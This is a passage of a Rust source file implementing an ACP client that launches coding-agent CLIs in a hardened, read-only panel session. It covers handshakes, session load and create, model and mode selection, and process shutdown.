use std::collections::{HashMap, VecDeque};
use std::process::Stdio;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, LazyLock, Mutex};
use std::time::Duration;

use serde_json::{Value, json};
use tokio::io::BufReader;
use tokio::process::{Child, ChildStdout};
use tokio::sync::{mpsc, oneshot};

use crate::invocation::wsl_tracked_stop;
use crate::invocation::{Invocation, McpEndpoint, RunPlan};
use crate::panel_session::jsonrpc::{
    INTERRUPT_WRITE_TIMEOUT, IncomingMessage, JsonRpcWriter, WaitError, WriteInterrupt,
    parse_incoming,
};
use crate::panel_session::policy::{
    AcpPermissionPolicy, friendly_tool_step, is_allowed_acp_tool_call_for,
};
use crate::panel_session::{
    CallbackWrite, MAX_STDERR_LINE_BYTES, PanelModelOption, PanelSessionConfig, PanelSessionEvent,
    PanelTurnOutcome, PendingCancel, SessionCommand, drain_queued_cancel, kill_child_process,
    normalized_model_override, normalized_program, race_callback_write, read_bounded_line,
    read_bounded_line_with_limit, resolve_session_cwd, spawn_stderr_collector, stop_in_distro,
    wrap_environment,
};
use crate::parse::RunEvent;
use crate::profile::AgentProfile;
use crate::runner::{RunOutcome, RunStatus, RunUpdate, command_for};
use crate::template::split_command;

const HANDSHAKE_TIMEOUT: Duration = Duration::from_secs(30);
const MODEL_LIST_TIMEOUT: Duration = Duration::from_secs(15);
const PROBE_TIMEOUT: Duration = Duration::from_secs(10);
/// Best-effort `session/close` before an agent process goes away, bounded on its own.
const SESSION_CLOSE_TIMEOUT: Duration = Duration::from_secs(2);
/// The only ACP protocol version this client speaks.
const ACP_PROTOCOL_VERSION: u64 = 1;
const INTERRUPT_GRACE: Duration = Duration::from_secs(5);
/// Strict allowlist of user-configured Copilot CLI flags forwarded into read-only ACP sessions.
/// Dangerous flags such as `--allow-all`, `--yolo`, `--allow-all-tools`, and `--add-dir` are dropped.
const ALLOWED_COPILOT_USER_FLAGS: [&str; 3] = ["--model", "--effort", "--reasoning-effort"];
/// Read-only hardening flags passed to `copilot --acp --stdio` in the chat Agents panel.
const COPILOT_PANEL_HARDENING_ARGS: [&str; 9] = [
    "--disable-builtin-mcps",
    "--deny-tool=write",
    "--deny-tool=shell",
    "--deny-tool=url",
    "--deny-tool=teams(write_message)",
    "--deny-tool=teams(add_reaction)",
    "--deny-tool=teams(create_meeting)",
    "--deny-tool=teams(wait_for_event)",
    "--deny-tool=teams(schedule_wakeup)",
];

struct AcpProcess {
    child: Child,
    writer: JsonRpcWriter,
    stdout: BufReader<ChildStdout>,
    line_buf: Vec<u8>,
    stderr_tail: Arc<Mutex<VecDeque<String>>>,
    stderr_task: tokio::task::JoinHandle<()>,
    session_id: String,
    started_fresh: bool,
    system_prompt_sent: bool,
    /// The agent advertised `session/close`: its session is closed before the process goes.
    close_supported: bool,
    /// Ends the agent inside its distro (WSL only): it can outlive the `wsl.exe` launcher.
    wsl_stop: Option<Invocation>,
}

impl AcpProcess {
    async fn shutdown(mut self) {
        if self.close_supported && !self.writer.is_poisoned() {
            close_session(
                &mut self.writer,
                &mut self.stdout,
                &mut self.line_buf,
                &self.session_id,
            )
            .await;
        }
        drop(self.writer);
        if tokio::time::timeout(Duration::from_secs(2), self.child.wait())
            .await
            .is_err()
        {
            kill_child_process(&mut self.child).await;
        }
        stop_in_distro(self.wsl_stop.as_ref(), Some(&self.session_id)).await;
        self.stderr_task.abort();
    }
}

/// True when the agent advertised `session/close` in its `initialize` answer.
fn supports_close(init_result: &Value) -> bool {
    init_result
        .pointer("/agentCapabilities/sessionCapabilities/close")
        .is_some_and(|close| !close.is_null() && close != &Value::Bool(false))
}

/// Asks the agent to close `session_id` so it frees the session's resources, and waits for its
/// answer within [`SESSION_CLOSE_TIMEOUT`]. Requests the agent sends meanwhile are refused: the
/// session is going away. Used only right before the process is stopped, which happens anyway
/// when the agent is slow or the close fails.
async fn close_session(
    writer: &mut JsonRpcWriter,
    stdout: &mut BufReader<ChildStdout>,
    line_buf: &mut Vec<u8>,
    session_id: &str,
) {
    let _ = tokio::time::timeout(SESSION_CLOSE_TIMEOUT, async {
        let close_id = writer
            .send_request("session/close", json!({ "sessionId": session_id }))
            .await?;
        loop {
            let Some(line) = read_bounded_line(stdout, line_buf)
                .await
                .map_err(|error| error.to_string())?
            else {
                return Ok(());
            };
            match parse_incoming(&line) {
                Some(
                    IncomingMessage::Response { id, .. }
                    | IncomingMessage::MalformedResponse { id },
                ) if id == close_id => return Ok(()),
                Some(IncomingMessage::Request { id, method, .. }) => {
                    if method == "session/request_permission" {
                        writer.send_response(id, cancelled_permission()).await?;
                    } else {
                        writer
                            .send_error(id, -32601, "the session is closing")
                            .await?;
                    }
                }
                _ => {}
            }
        }
    })
    .await
    .unwrap_or(Ok::<(), String>(()));
}

enum StartupResult {
    Ready(AcpProcess),
    Interrupted {
        should_exit: bool,
        /// The agent rejected the saved session, so it is not reported back as resumable.
        forget_session: bool,
    },
    Failed(String),
    /// The saved session can no longer be used: the transport failed while reopening it, or the
    /// agent rejected it and setting up the fresh replacement then failed. The process is gone;
    /// the next question starts a fresh session.
    ResumeFailed(String),
}

pub(crate) fn build_acp_invocation(config: &PanelSessionConfig) -> Result<Invocation, String> {
    let raw_tokens = split_command(&config.profile.command);
    let Some(program) = raw_tokens
        .first()
        .cloned()
        .filter(|token| !token.is_empty())
    else {
        return Err("the agent command is empty".to_owned());
    };

    let program_name = normalized_program(&program);
    let args = if program_name == "copilot" {
        build_copilot_acp_args(&raw_tokens[1..], config.model_override.as_deref())
    } else {
        let mut args: Vec<String> = raw_tokens[1..]
            .iter()
            .filter(|token| *token != "{prompt}" && *token != "{session_id}")
            .cloned()
            .collect();

        // Upgrade legacy `agy -p` command forms in-flight to the official `agy acp` interface.
        if program_name == "agy" && !args.iter().any(|token| token == "acp") {
            args.retain(|token| token != "-p" && token != "--print");
            args.insert(0, "acp".to_owned());
        }
        args
    };

    Ok(wrap_environment(
        &config.profile.environment,
        &config.working_dir,
        program,
        args,
    ))
}

/// Builds a hardened `copilot --acp --stdio` argument list for the chat Agents panel.
/// Upgrades one-shot `copilot -p ...` presets transparently and strips dangerous flags.
fn build_copilot_acp_args(raw_args: &[String], model_override: Option<&str>) -> Vec<String> {
    let model_override = normalized_model_override(model_override);
    let mut args = vec!["--acp".to_owned(), "--stdio".to_owned()];
    args.extend(COPILOT_PANEL_HARDENING_ARGS.iter().map(|s| (*s).to_owned()));

    let mut index = 0;
    while index < raw_args.len() {
        let token = &raw_args[index];
        if ALLOWED_COPILOT_USER_FLAGS.contains(&token.as_str()) {
            if let Some(value) = raw_args.get(index + 1)
                && !value.starts_with('-')
            {
                if !(model_override.is_some() && token == "--model") {
                    args.push(token.clone());
                    args.push(value.clone());
                }
                index += 2;
                continue;
            }
        } else if ALLOWED_COPILOT_USER_FLAGS
            .iter()
            .any(|flag| token.starts_with(&format!("{flag}=")))
            && !token
                .split_once('=')
                .is_some_and(|(_, value)| value.is_empty() || value.starts_with('-'))
            && !(model_override.is_some() && token.starts_with("--model="))
        {
            args.push(token.clone());
        }
        index += 1;
    }

    if let Some(model) = model_override {
        args.push("--model".to_owned());
        args.push(model.to_owned());
    }
    args
}

fn build_mcp_servers(init_result: &Value, mcp: Option<&McpEndpoint>) -> Value {
    let supports_http = init_result
        .pointer("/agentCapabilities/mcpCapabilities/http")
        .and_then(Value::as_bool)
        == Some(true);
    // Only pass HTTP MCP servers when the agent advertises HTTP MCP support; strict ACP agents
    // reject the entire session when given an unsupported transport.
    if !supports_http {
        return json!([]);
    }
    match mcp {
        Some(endpoint) => json!([{
            "type": "http",
            "name": "teams",
            "url": endpoint.url,
            "headers": [{
                "name": "Authorization",
                "value": format!("Bearer {}", endpoint.token),
            }],
        }]),
        None => json!([]),
    }
}

/// How the agent lets the client switch its session to a read-only or plan mode.
#[derive(Clone, Debug, PartialEq, Eq)]
enum ReadOnlyMode {
    /// A value of a session config option of category `mode` (`session/set_config_option`).
    ConfigOption { config_id: String, value: String },
    /// A legacy session mode (`session/set_mode`).
    Mode(String),
}

/// Picks the read-only choice among `(id, name)` pairs, most specific name first.
fn pick_read_only(choices: &[(&str, &str)]) -> Option<String> {
    ["read_only", "read-only", "readonly", "plan", "ask"]
        .iter()
        .find_map(|wanted| {
            choices.iter().find_map(|(id, name)| {
                (id.eq_ignore_ascii_case(wanted) || name.eq_ignore_ascii_case(wanted))
                    .then(|| (*id).to_owned())
            })
        })
}

/// Finds a read-only or plan mode advertised by the ACP agent in `session/new` or `session/load`:
/// a value of the `mode` session config option first (ACP v1 asks clients to prefer config
/// options), else a legacy session mode.
fn find_read_only_mode(session_result: &Value) -> Option<ReadOnlyMode> {
    let mode_option = session_result
        .get("configOptions")
        .and_then(Value::as_array)
        .and_then(|entries| {
            entries.iter().find(|entry| {
                entry.get("category").and_then(Value::as_str) == Some("mode")
                    && entry
                        .get("type")
                        .and_then(Value::as_str)
                        .unwrap_or("select")
                        == "select"
            })
        });
    if let Some(option) = mode_option
        && let Some(config_id) = option.get("id").and_then(Value::as_str)
    {
        let values: Vec<(&str, &str)> = option
            .get("options")
            .and_then(Value::as_array)
            .into_iter()
            .flatten()
            .flat_map(
                |entry| match entry.get("options").and_then(Value::as_array) {
                    Some(group) => group.iter().collect::<Vec<_>>(),
                    None => vec![entry],
                },
            )
            .filter_map(|entry| {
                let value = entry.get("value").and_then(Value::as_str)?;
                let name = entry.get("name").and_then(Value::as_str).unwrap_or("");
                Some((value, name))
            })
            .collect();
        if let Some(value) = pick_read_only(&values) {
            return Some(ReadOnlyMode::ConfigOption {
                config_id: config_id.to_owned(),
                value,
            });
        }
    }
    let modes: Vec<(&str, &str)> = session_result
        .pointer("/modes/availableModes")
        .and_then(Value::as_array)?
        .iter()
        .filter_map(|mode| {
            let id = mode.get("id").and_then(Value::as_str)?;
            let name = mode.get("name").and_then(Value::as_str).unwrap_or("");
            Some((id, name))
        })
        .collect();
    pick_read_only(&modes).map(ReadOnlyMode::Mode)
}

async fn maybe_select_read_only_mode(
    writer: &mut JsonRpcWriter,
    stdout: &mut BufReader<ChildStdout>,
    line_buf: &mut Vec<u8>,
    session_id: &str,
    session_result: &Value,
    stderr_tail: &Arc<Mutex<VecDeque<String>>>,
    policy: AcpPermissionPolicy,
    allowed_root: Option<&str>,
) -> Result<(), String> {
    if policy != AcpPermissionPolicy::PanelReadOnly {
        return Ok(());
    }
    let Some(mode) = find_read_only_mode(session_result) else {
        return Ok(());
    };
    let (method, params) = match mode {
        ReadOnlyMode::ConfigOption { config_id, value } => (
            "session/set_config_option",
            json!({
                "sessionId": session_id,
                "configId": config_id,
                "value": value,
            }),
        ),
        ReadOnlyMode::Mode(mode_id) => (
            "session/set_mode",
            json!({
                "sessionId": session_id,
                "modeId": mode_id,
            }),
        ),
    };
    let req_id = writer.send_request(method, params).await?;
    match wait_for_handshake_response(
        writer,
        stdout,
        line_buf,
        &req_id,
        stderr_tail,
        policy,
        allowed_root,
    )
    .await
    {
        // An adapter may decline the mode switch; the permission policy still applies.
        Ok(_) => Ok(()),
        Err(error) if error.is_rejection() && !writer.is_poisoned() => Ok(()),
        // A failed write (including a permission reply sent while waiting) or a dead transport
        // leaves the session unusable.
        Err(error) => Err(error.into()),
    }
}

fn find_model_config_option_id(session_result: &Value) -> Option<String> {
    session_result
        .get("configOptions")
        .and_then(Value::as_array)?
        .iter()
        .find(|entry| entry.get("category").and_then(Value::as_str) == Some("model"))
        .and_then(|entry| entry.get("id").and_then(Value::as_str))
        .map(str::trim)
        .filter(|id| !id.is_empty())
        .map(str::to_owned)
}

fn current_session_model(session_result: &Value) -> Option<&str> {
    session_result
        .pointer("/models/currentModelId")
        .and_then(Value::as_str)
        .or_else(|| {
            session_result
                .get("configOptions")
                .and_then(Value::as_array)?
                .iter()
                .find(|entry| entry.get("category").and_then(Value::as_str) == Some("model"))
                .and_then(|entry| entry.get("currentValue").and_then(Value::as_str))
        })
        .map(str::trim)
        .filter(|value| !value.is_empty())
}

async fn maybe_select_model(
    writer: &mut JsonRpcWriter,
    stdout: &mut BufReader<ChildStdout>,
    line_buf: &mut Vec<u8>,
    session_id: &str,
    session_result: &Value,
    model_id: &str,
    stderr_tail: &Arc<Mutex<VecDeque<String>>>,
    policy: AcpPermissionPolicy,
    allowed_root: Option<&str>,
) -> Result<(), WaitError> {
    if current_session_model(session_result) == Some(model_id) {
        return Ok(());
    }
    let (method, params) = match find_model_config_option_id(session_result) {
        Some(config_id) => (
            "session/set_config_option",
            json!({
                "sessionId": session_id,
                "configId": config_id,
                "value": model_id,
            }),
        ),
        None => (
            "session/set_model",
            json!({
                "sessionId": session_id,
                "modelId": model_id,
            }),
        ),
    };
    let req_id = writer
        .send_request(method, params)
        .await
        .map_err(WaitError::Transport)?;
    let selected = wait_for_handshake_response(
        writer,
        stdout,
        line_buf,
        &req_id,
        stderr_tail,
        policy,
        allowed_root,
    )
    .await;
    match selected {
        // A reply to a request the agent sent meanwhile may have failed: then the answer does not
        // count as a mere refusal.
        Err(WaitError::Rejected(message)) if writer.is_poisoned() => {
            Err(WaitError::Transport(message))
        }
        Err(error) => Err(match error {
            WaitError::Rejected(message) => {
                WaitError::Rejected(format!("failed to select model {model_id}: {message}"))
            }
            WaitError::Transport(message) => {
                WaitError::Transport(format!("failed to select model {model_id}: {message}"))
            }
        }),
        Ok(_) => Ok(()),
    }
}

/// Sends `initialize` and checks the agent agreed to ACP v1 before any session request.
async fn initialize_agent(
    writer: &mut JsonRpcWriter,
    stdout: &mut BufReader<ChildStdout>,
    line_buf: &mut Vec<u8>,
    stderr_tail: &Arc<Mutex<VecDeque<String>>>,
    policy: AcpPermissionPolicy,
    allowed_root: Option<&str>,
) -> Result<Value, String> {
    // Advertise no client-hosted fs/terminal capabilities. An ACP agent's own built-in tools are
    // governed by `session/request_permission` (plus any advertised read-only mode).
    let init_id = writer
        .send_request(
            "initialize",
            json!({
                "protocolVersion": ACP_PROTOCOL_VERSION,
                "clientCapabilities": {},
                "clientInfo": {
                    "name": "rusty-teams",
                    "version": env!("CARGO_PKG_VERSION"),
                },
            }),
        )
        .await?;
    let init_result = wait_for_handshake_response(
        writer,
        stdout,
        line_buf,
        &init_id,
        stderr_tail,
        policy,
        allowed_root,
    )
    .await?;
    check_protocol_version(&init_result)?;
    Ok(init_result)
}

/// ACP has both sides agree on one version: an agent that answers with another one cannot be
/// driven with v1 session requests. An answer without a version is taken as v1.
fn check_protocol_version(init_result: &Value) -> Result<(), String> {
    match init_result.get("protocolVersion") {
        None => Ok(()),
        Some(version) if version.as_u64() == Some(ACP_PROTOCOL_VERSION) => Ok(()),
        Some(version) => Err(format!(
            "the ACP agent uses protocol version {version}, but Rusty Teams supports only version {ACP_PROTOCOL_VERSION}"
        )),
    }
}

/// The model a fresh session of each ACP command starts with (its default), learned from the
/// sessions this app run created; `None` when a fresh session reports no model. A resumed session
/// may restore the model it last used, so when the user picks Default the actor sets this one
/// again.
static DEFAULT_MODELS: LazyLock<Mutex<HashMap<String, Option<String>>>> =
    LazyLock::new(|| Mutex::new(HashMap::new()));

fn default_model_key(profile: &AgentProfile) -> String {
    format!("{:?}\n{}", profile.environment, profile.command)
}

fn remember_default_model(profile: &AgentProfile, fresh_session_result: &Value) {
    if let Ok(mut models) = DEFAULT_MODELS.lock() {
        models.insert(
            default_model_key(profile),
            current_session_model(fresh_session_result).map(str::to_owned),
        );
    }
}

/// `None` while this app run has not seen a fresh session of the command; `Some(None)` when its
/// fresh sessions report no model.
fn known_default_model(profile: &AgentProfile) -> Option<Option<String>> {
    DEFAULT_MODELS
        .lock()
        .ok()?
        .get(&default_model_key(profile))
        .cloned()
}

/// Queries an ACP agent's `session/new` response for its advertised `models.availableModels`.
pub(crate) async fn list_models(profile: &AgentProfile) -> Result<Vec<PanelModelOption>, String> {
    let config = PanelSessionConfig {
        profile: profile.clone(),
        working_dir: "~".to_owned(),
        system_prompt: String::new(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    };
    let cwd = resolve_session_cwd(&profile.environment, &config.working_dir).await;
    let invocation = build_acp_invocation(&config)?;
    let mut command = command_for(&invocation);
    command
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = command
        .spawn()
        .map_err(|error| format!("cannot start {}: {error}", invocation.program))?;
    let (Some(stdin), Some(stdout), Some(stderr)) =
        (child.stdin.take(), child.stdout.take(), child.stderr.take())
    else {
        kill_child_process(&mut child).await;
        return Err("cannot attach to ACP agent pipes".to_owned());
    };
    let (stderr_tail, stderr_task) = spawn_stderr_collector(stderr);
    let mut writer = JsonRpcWriter::new(stdin);
    let mut stdout_reader = BufReader::new(stdout);
    let mut line_buf = Vec::new();
    let policy = AcpPermissionPolicy::PanelReadOnly;

    let discovered = tokio::time::timeout(MODEL_LIST_TIMEOUT, async {
        let init_result = initialize_agent(
            &mut writer,
            &mut stdout_reader,
            &mut line_buf,
            &stderr_tail,
            policy,
            None,
        )
        .await?;
        let (session_id, session_result) = create_new_session(
            &mut writer,
            &mut stdout_reader,
            &mut line_buf,
            &cwd,
            &json!([]),
            &stderr_tail,
            policy,
            None,
        )
        .await?;
        remember_default_model(profile, &session_result);
        Ok::<_, String>((parse_acp_models(&session_result), session_id, init_result))
    })
    .await
    .unwrap_or_else(|_| Err("ACP agent timed out listing models".to_owned()));
    // Close the probe session when the adapter advertises `session/close` so discovery does not
    // leave empty sessions in the adapter's history. The list is already settled: a slow or
    // failed close, bounded on its own, cannot turn it into an error.
    if let Ok((_, session_id, init_result)) = &discovered
        && supports_close(init_result)
    {
        close_session(&mut writer, &mut stdout_reader, &mut line_buf, session_id).await;
    }
    let result = discovered.map(|(models, ..)| models);

    drop(writer);
    kill_child_process(&mut child).await;
    stderr_task.abort();
    result
}

/// Settings' Test for an ACP agent: starts the configured command and completes a bounded
/// `initialize` handshake (an ACP server need not accept `--version`). Reports the agent's
/// advertised name and version when it sends them.
pub(crate) async fn probe(profile: &AgentProfile) -> Result<String, String> {
    let config = PanelSessionConfig {
        profile: profile.clone(),
        working_dir: "~".to_owned(),
        system_prompt: String::new(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    };
    let invocation = build_acp_invocation(&config)?;
    let mut command = command_for(&invocation);
    command
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = command
        .spawn()
        .map_err(|error| format!("cannot start {}: {error}", invocation.program))?;
    let (Some(stdin), Some(stdout), Some(stderr)) =
        (child.stdin.take(), child.stdout.take(), child.stderr.take())
    else {
        kill_child_process(&mut child).await;
        return Err("cannot attach to ACP agent pipes".to_owned());
    };
    let (stderr_tail, stderr_task) = spawn_stderr_collector(stderr);
    let mut writer = JsonRpcWriter::new(stdin);
    let mut stdout_reader = BufReader::new(stdout);
    let mut line_buf = Vec::new();
    let result = tokio::time::timeout(PROBE_TIMEOUT, async {
        let init_result = initialize_agent(
            &mut writer,
            &mut stdout_reader,
            &mut line_buf,
            &stderr_tail,
            AcpPermissionPolicy::PanelReadOnly,
            None,
        )
        .await?;
        Ok(probe_summary(&init_result))
    })
    .await
    .unwrap_or_else(|_| Err("no ACP answer within 10 seconds".to_owned()));
    drop(writer);
    kill_child_process(&mut child).await;
    stderr_task.abort();
    result
}

fn probe_summary(init_result: &Value) -> String {
    let info = |key: &str| {
        init_result
            .pointer(&format!("/agentInfo/{key}"))
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|value| !value.is_empty())
    };
    let name = info("title").or_else(|| info("name"));
    // `initialize_agent` already refused any other version.
    let protocol = ACP_PROTOCOL_VERSION;
    match (name, info("version")) {
        (Some(name), Some(version)) => format!("{name} {version} (ACP v{protocol})"),
        (Some(name), None) => format!("{name} (ACP v{protocol})"),
        _ => format!("ACP v{protocol}"),
    }
}

fn parse_acp_models(session_result: &Value) -> Vec<PanelModelOption> {
    let current = session_result
        .pointer("/models/currentModelId")
        .and_then(Value::as_str);
    let mut options = Vec::new();
    if let Some(models) = session_result
        .pointer("/models/availableModels")
        .and_then(Value::as_array)
    {
        for entry in models {
            let Some(id) = entry
                .get("modelId")
                .or_else(|| entry.get("id"))
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|id| !id.is_empty())
            else {
                continue;
            };
            let label = entry
                .get("name")
                .or_else(|| entry.get("title"))
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|label| !label.is_empty())
                .unwrap_or(id)
                .to_owned();
            if !options
                .iter()
                .any(|existing: &PanelModelOption| existing.id == id)
            {
                options.push(PanelModelOption {
                    id: id.to_owned(),
                    label,
                    is_default: current == Some(id),
                });
            }
        }
    }
    if !options.is_empty() {
        return options;
    }
    // Fallback: newer ACP adapters advertise models via `configOptions` with `category: "model"`.
    let Some(model_config) = session_result
        .get("configOptions")
        .and_then(Value::as_array)
        .and_then(|items| {
            items
                .iter()
                .find(|entry| entry.get("category").and_then(Value::as_str) == Some("model"))
        })
    else {
        return options;
    };
    let current_value = model_config.get("currentValue").and_then(Value::as_str);
    let Some(config_options) = model_config.get("options").and_then(Value::as_array) else {
        return options;
    };
    // Options may come flat or in groups (`{ group, name, options: [...] }`): take every option
    // in order either way.
    let flattened = config_options.iter().flat_map(|entry| {
        match entry.get("options").and_then(Value::as_array) {
            Some(group) => group.iter().collect::<Vec<_>>(),
            None => vec![entry],
        }
    });
    for entry in flattened {
        let Some(id) = entry
            .get("value")
            .or_else(|| entry.get("id"))
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|id| !id.is_empty())
        else {
            continue;
        };
        let label = entry
            .get("name")
            .or_else(|| entry.get("label"))
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|label| !label.is_empty())
            .unwrap_or(id)
            .to_owned();
        if !options
            .iter()
            .any(|existing: &PanelModelOption| existing.id == id)
        {
            options.push(PanelModelOption {
                id: id.to_owned(),
                label,
                is_default: current_value == Some(id),
            });
        }
    }
    options
}

async fn spawn_and_initialize(
    config: &PanelSessionConfig,
    resume_session_id: Option<&str>,
    events: &mpsc::UnboundedSender<PanelSessionEvent>,
    commands: &mut mpsc::UnboundedReceiver<SessionCommand>,
    policy: AcpPermissionPolicy,
) -> StartupResult {
    let cwd = resolve_session_cwd(&config.profile.environment, &config.working_dir).await;
    let invocation = match build_acp_invocation(config) {
        Ok(invocation) => invocation,
        Err(error) => return StartupResult::Failed(error),
    };
    let wsl_stop = wsl_tracked_stop(&invocation);
    let mut command = command_for(&invocation);
    command
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = match command.spawn() {
        Ok(child) => child,
        Err(error) => {
            return StartupResult::Failed(format!("cannot start {}: {error}", invocation.program));
        }
    };

    let (Some(stdin), Some(stdout), Some(stderr)) =
        (child.stdin.take(), child.stdout.take(), child.stderr.take())
    else {
        kill_child_process(&mut child).await;
        return StartupResult::Failed("cannot attach to ACP agent pipes".to_owned());
    };

    let (stderr_tail, stderr_task) = spawn_stderr_collector(stderr);
    let mut writer = JsonRpcWriter::new(stdin);
    let mut stdout_reader = BufReader::new(stdout);
    let mut line_buf = Vec::new();
    let resume_transport_failed = AtomicBool::new(false);
    // Set once the agent rejected the saved session and startup committed to a fresh one: from
    // then on the old id is never reported back, whatever happens to the fresh setup.
    let resume_rejected = AtomicBool::new(false);

    let handshake_result = {
        let handshake = async {
            let init_result = initialize_agent(
                &mut writer,
                &mut stdout_reader,
                &mut line_buf,
                &stderr_tail,
                policy,
                None,
            )
            .await?;

            let supports_load = init_result
                .pointer("/agentCapabilities/loadSession")
                .and_then(Value::as_bool)
                == Some(true);
            let close_supported = supports_close(&init_result);
            let mcp_servers = build_mcp_servers(&init_result, config.mcp.as_ref());
            let model_override = normalized_model_override(config.model_override.as_deref());
            let reopen_id = resume_session_id.filter(|_| supports_load);

            // Default is picked for a session about to be reopened, and this app run has not
            // learned the command's default model yet. A throwaway fresh session starts on it, so
            // the reopened session can be set back to it. It gets no Teams tools.
            if model_override.is_none()
                && reopen_id.is_some()
                && known_default_model(&config.profile).is_none()
            {
                let (probe_id, probe_result) = create_new_session(
                    &mut writer,
                    &mut stdout_reader,
                    &mut line_buf,
                    &cwd,
                    &json!([]),
                    &stderr_tail,
                    policy,
                    None,
                )
                .await?;
                remember_default_model(&config.profile, &probe_result);
                if close_supported {
                    // Not waited for: its answer, when it comes, is skipped like any other.
                    writer
                        .send_request("session/close", json!({ "sessionId": probe_id }))
                        .await?;
                }
            }

            // Whether a prompt was ever accepted in the session: the agent replays a loaded
            // session's conversation before answering `session/load`. A session that was only
            // allocated (its first question stopped before it was sent) replays nothing.
            let mut replayed_history = false;
            let mut loaded: Option<(String, Value)> = None;
            if let Some(existing_id) = reopen_id {
                // A failed write is a transport failure like a failed read: the process is
                // unusable and the saved session is not retried on the next question.
                let load_id = writer
                    .send_request(
                        "session/load",
                        json!({
                            "sessionId": existing_id,
                            "cwd": cwd,
                            "mcpServers": mcp_servers,
                        }),
                    )
                    .await
                    .inspect_err(|_| resume_transport_failed.store(true, Ordering::SeqCst))?;
                match wait_for_handshake_response_observing(
                    &mut writer,
                    &mut stdout_reader,
                    &mut line_buf,
                    &load_id,
                    &stderr_tail,
                    policy,
                    None,
                    existing_id,
                    &mut replayed_history,
                )
                .await
                {
                    Ok(result) => {
                        let loaded_id = result
                            .get("sessionId")
                            .and_then(Value::as_str)
                            .unwrap_or(existing_id)
                            .to_owned();
                        loaded = Some((loaded_id, result));
                    }
                    // Only a rejected load falls back to a fresh session. A transport failure
                    // means this process is unusable, so it is reported instead of reused.
                    Err(error) if !error.is_rejection() || writer.is_poisoned() => {
                        resume_transport_failed.store(true, Ordering::SeqCst);
                        return Err(String::from(error));
                    }
                    Err(_) => {}
                }
            }

            // A reopened session restores the model it last used. With Default picked, it is set
            // back to the command's default; an agent that refuses gets a fresh session instead,
            // which starts on the default, rather than silently keeping another model.
            let mut keep_loaded = loaded.is_some();
            if let Some((loaded_id, loaded_result)) = &loaded
                && model_override.is_none()
                && let Some(Some(default)) = known_default_model(&config.profile)
            {
                match maybe_select_model(
                    &mut writer,
                    &mut stdout_reader,
                    &mut line_buf,
                    loaded_id,
                    loaded_result,
                    &default,
                    &stderr_tail,
                    policy,
                    None,
                )
                .await
                {
                    Ok(()) => {}
                    Err(error) if error.is_rejection() => keep_loaded = false,
                    Err(error) => return Err(error.into()),
                }
            }

            let (session_id, session_result, started_fresh) = match loaded {
                Some((loaded_id, result)) if keep_loaded => (loaded_id, result, false),
                _ => {
                    if resume_session_id.is_some() {
                        // Startup committed to a fresh session (the agent cannot reopen sessions,
                        // rejected this one, or would keep another model): from then on the old
                        // id is never reported back, whatever happens to the fresh setup.
                        resume_rejected.store(true, Ordering::SeqCst);
                        let _ = events.send(PanelSessionEvent::SessionReset);
                    }
                    let (created_id, result) = create_new_session(
                        &mut writer,
                        &mut stdout_reader,
                        &mut line_buf,
                        &cwd,
                        &mcp_servers,
                        &stderr_tail,
                        policy,
                        None,
                    )
                    .await?;
                    (created_id, result, true)
                }
            };

            maybe_select_read_only_mode(
                &mut writer,
                &mut stdout_reader,
                &mut line_buf,
                &session_id,
                &session_result,
                &stderr_tail,
                policy,
                None,
            )
            .await?;

            if let Some(model) = model_override {
                maybe_select_model(
                    &mut writer,
                    &mut stdout_reader,
                    &mut line_buf,
                    &session_id,
                    &session_result,
                    model,
                    &stderr_tail,
                    policy,
                    None,
                )
                .await?;
            } else if started_fresh {
                remember_default_model(&config.profile, &session_result);
            }

            let prompt_accepted = !started_fresh && replayed_history;
            Ok::<(String, bool, bool, bool), String>((
                session_id,
                started_fresh,
                prompt_accepted,
                close_supported,
            ))
        };

        tokio::pin!(handshake);
        loop {
            tokio::select! {
                biased;
                command = commands.recv() => match command {
                    Some(SessionCommand::Interrupt) => break Err((true, false, String::new())),
                    Some(SessionCommand::Shutdown) | None => break Err((true, true, String::new())),
                    Some(SessionCommand::Ask { done, .. }) => {
                        let _ = done.send(PanelTurnOutcome::Failed {
                            message: "another question is already running".to_owned(),
                            session_id: resume_session_id
                                .filter(|_| !resume_rejected.load(Ordering::SeqCst))
                                .map(str::to_owned),
                        });
                    }
                },
                result = &mut handshake => match result {
                    Ok(started) => break Ok(started),
                    Err(message) => break Err((false, false, message)),
                }
            }
        }
    };

    let (session_id, started_fresh, prompt_accepted, close_supported) = match handshake_result {
        Ok(started) => started,
        Err((cancelled, should_exit, message)) => {
            drop(writer);
            kill_child_process(&mut child).await;
            stop_in_distro(wsl_stop.as_ref(), resume_session_id).await;
            stderr_task.abort();
            let forget_session = resume_rejected.load(Ordering::SeqCst);
            if cancelled {
                let _ = events.send(PanelSessionEvent::TurnInterrupted);
                return StartupResult::Interrupted {
                    should_exit,
                    forget_session,
                };
            }
            if forget_session || resume_transport_failed.load(Ordering::SeqCst) {
                return StartupResult::ResumeFailed(message);
            }
            return StartupResult::Failed(message);
        }
    };

    let _ = events.send(PanelSessionEvent::SessionReady(session_id.clone()));

    StartupResult::Ready(AcpProcess {
        child,
        writer,
        stdout: stdout_reader,
        line_buf,
        stderr_tail,
        stderr_task,
        session_id,
        started_fresh,
        system_prompt_sent: prompt_accepted,
        close_supported,
        wsl_stop,
    })
}

async fn create_new_session(
    writer: &mut JsonRpcWriter,
    stdout: &mut BufReader<ChildStdout>,
    line_buf: &mut Vec<u8>,
    cwd: &str,
    mcp_servers: &Value,
    stderr_tail: &Arc<Mutex<VecDeque<String>>>,
    policy: AcpPermissionPolicy,
    allowed_root: Option<&str>,
) -> Result<(String, Value), String> {
    let new_id = writer
        .send_request(
            "session/new",
            json!({
                "cwd": cwd,
                "mcpServers": mcp_servers,
            }),
        )
        .await?;
    let result = wait_for_handshake_response(
        writer,
        stdout,
